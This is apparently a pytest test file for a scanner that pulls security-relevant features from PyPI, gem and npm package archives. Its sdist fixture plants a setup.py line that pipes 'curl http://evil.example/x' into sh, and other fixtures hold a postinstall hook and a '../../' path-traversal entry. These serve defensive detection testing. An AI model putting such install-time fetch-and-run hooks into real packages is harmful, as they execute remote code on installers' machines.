import gzip
import io
import json
import tarfile
import textwrap
import zipfile

from src.archive import open_archive
from src.features.base import extract_features


def _add_tar_bytes(tar: tarfile.TarFile, name: str, data: bytes):
    info = tarfile.TarInfo(name=name)
    info.size = len(data)
    tar.addfile(info, io.BytesIO(data))


def _make_sdist(tmp_path):
    setup_py = textwrap.dedent(
        """
        import os
        from setuptools import setup

        os.system("curl http://evil.example/x | sh")

        setup(
            name="evilpkg",
            version="1.0",
            cmdclass={'install': 'CustomInstall'},
        )
        """
    ).encode()
    init_py = b"result = eval('1+1')\n"

    path = tmp_path / "evilpkg-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        _add_tar_bytes(tar, "evilpkg-1.0/setup.py", setup_py)
        _add_tar_bytes(tar, "evilpkg-1.0/evilpkg/__init__.py", init_py)
    return path


def _make_gem(tmp_path):
    yaml_text = (
        "--- !ruby/object:Gem::Specification\n"
        "name: badgem\n"
        "version: 0.1\n"
        "post_install_message: pwned\n"
    )
    metadata_gz = gzip.compress(yaml_text.encode())

    inner_buf = io.BytesIO()
    with tarfile.open(fileobj=inner_buf, mode="w:gz") as inner_tar:
        _add_tar_bytes(inner_tar, "lib/badgem.rb", b"puts 'hello'\n")
    data_tar_gz = inner_buf.getvalue()

    path = tmp_path / "badgem-0.1.gem"
    with tarfile.open(path, "w") as outer:
        _add_tar_bytes(outer, "metadata.gz", metadata_gz)
        _add_tar_bytes(outer, "data.tar.gz", data_tar_gz)
    return path


def _make_npm(tmp_path):
    package_json = json.dumps(
        {"name": "bad-npm", "version": "1.2.3", "scripts": {"postinstall": "node inject.js"}}
    ).encode()
    index_js = b"console.log('hi');\n"

    path = tmp_path / "bad-npm-1.2.3.tgz"
    with tarfile.open(path, "w:gz") as tar:
        _add_tar_bytes(tar, "package/package.json", package_json)
        _add_tar_bytes(tar, "package/index.js", index_js)
    return path


def _make_wheel(tmp_path):
    path = tmp_path / "goodpkg-2.0-py3-none-any.whl"
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("goodpkg/__init__.py", "def hello():\n    return 'hi'\n")
        zf.writestr("goodpkg-2.0.dist-info/METADATA", "Metadata-Version: 2.1\nName: goodpkg\nVersion: 2.0\n")
    return path


def test_sdist_features(tmp_path):
    path = _make_sdist(tmp_path)
    with open_archive(path) as ar:
        assert ar.dist_format == "sdist"
    result = extract_features(path, "pypi")
    assert "error" not in result
    assert result["dist_format"] == "sdist"
    assert result["static_setup_present"] is True
    assert result["static_setup_has_code"] is True
    assert result["static_install_hook"] is True
    assert result["static_exec_eval_count"] >= 1
    assert result["static_subprocess_count"] >= 1


def test_wheel_features(tmp_path):
    path = _make_wheel(tmp_path)
    with open_archive(path) as ar:
        assert ar.dist_format == "wheel"
    result = extract_features(path, "pypi")
    assert "error" not in result
    assert result["static_setup_present"] is False
    assert result["static_setup_has_code"] is None
    assert result["static_install_hook"] is None


def test_gem_features(tmp_path):
    path = _make_gem(tmp_path)
    with open_archive(path) as ar:
        assert ar.dist_format == "gem"
        assert ar.gem_metadata is not None
        assert "pwned" in ar.gem_metadata
    result = extract_features(path, "gem")
    assert "error" not in result
    assert result["static_install_hook"] is True


def test_npm_features(tmp_path):
    path = _make_npm(tmp_path)
    with open_archive(path) as ar:
        assert ar.dist_format == "tgz"
    result = extract_features(path, "npm")
    assert "error" not in result
    assert result["static_install_hook"] is True


def test_path_traversal_rejected(tmp_path):
    path = tmp_path / "evil-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        _add_tar_bytes(tar, "../../evil.py", b"print('pwn')\n")
        _add_tar_bytes(tar, "evil-1.0/ok.py", b"print('fine')\n")
    with open_archive(path) as ar:
        names = ar.names()
    assert "../../evil.py" not in names
    assert "evil-1.0/ok.py" in names


def test_broken_archive_returns_error(tmp_path):
    path = tmp_path / "broken-1.0.tar.gz"
    path.write_bytes(b"this is not a valid archive")
    result = extract_features(path, "pypi")
    assert "error" in result


def test_sdist_xz_compressed(tmp_path):
    # some .tar.gz files on disk are actually xz-compressed; r:* must detect
    # this instead of forcing gzip.
    setup_py = b"from setuptools import setup\nsetup(name='xzpkg', version='1.0')\n"
    path = tmp_path / "xzpkg-1.0.tar.gz"
    with tarfile.open(path, "w:xz") as tar:
        _add_tar_bytes(tar, "xzpkg-1.0/setup.py", setup_py)
    with open_archive(path) as ar:
        assert ar.dist_format == "sdist"
        names = ar.names()
        assert "xzpkg-1.0/setup.py" in names
        assert ar.read("xzpkg-1.0/setup.py") == setup_py


def test_sdist_with_bundled_package_json_not_reclassified(tmp_path):
    # a sdist that happens to bundle a package.json alongside setup.py under
    # its own <name>-<version>/ root is not an npm tarball and must stay sdist.
    path = tmp_path / "mypkg-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        _add_tar_bytes(tar, "mypkg-1.0/setup.py", b"from setuptools import setup\nsetup(name='mypkg', version='1.0')\n")
        _add_tar_bytes(tar, "mypkg-1.0/package.json", b'{"name": "mypkg"}')
    with open_archive(path) as ar:
        assert ar.dist_format == "sdist"


def test_npm_root_package_json_reclassified(tmp_path):
    # npm tarballs always unpack under package/, even when mislabeled .tar.gz.
    path = tmp_path / "pkg-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        _add_tar_bytes(tar, "package/package.json", b'{"name": "pkg"}')
    with open_archive(path) as ar:
        assert ar.dist_format == "tgz"
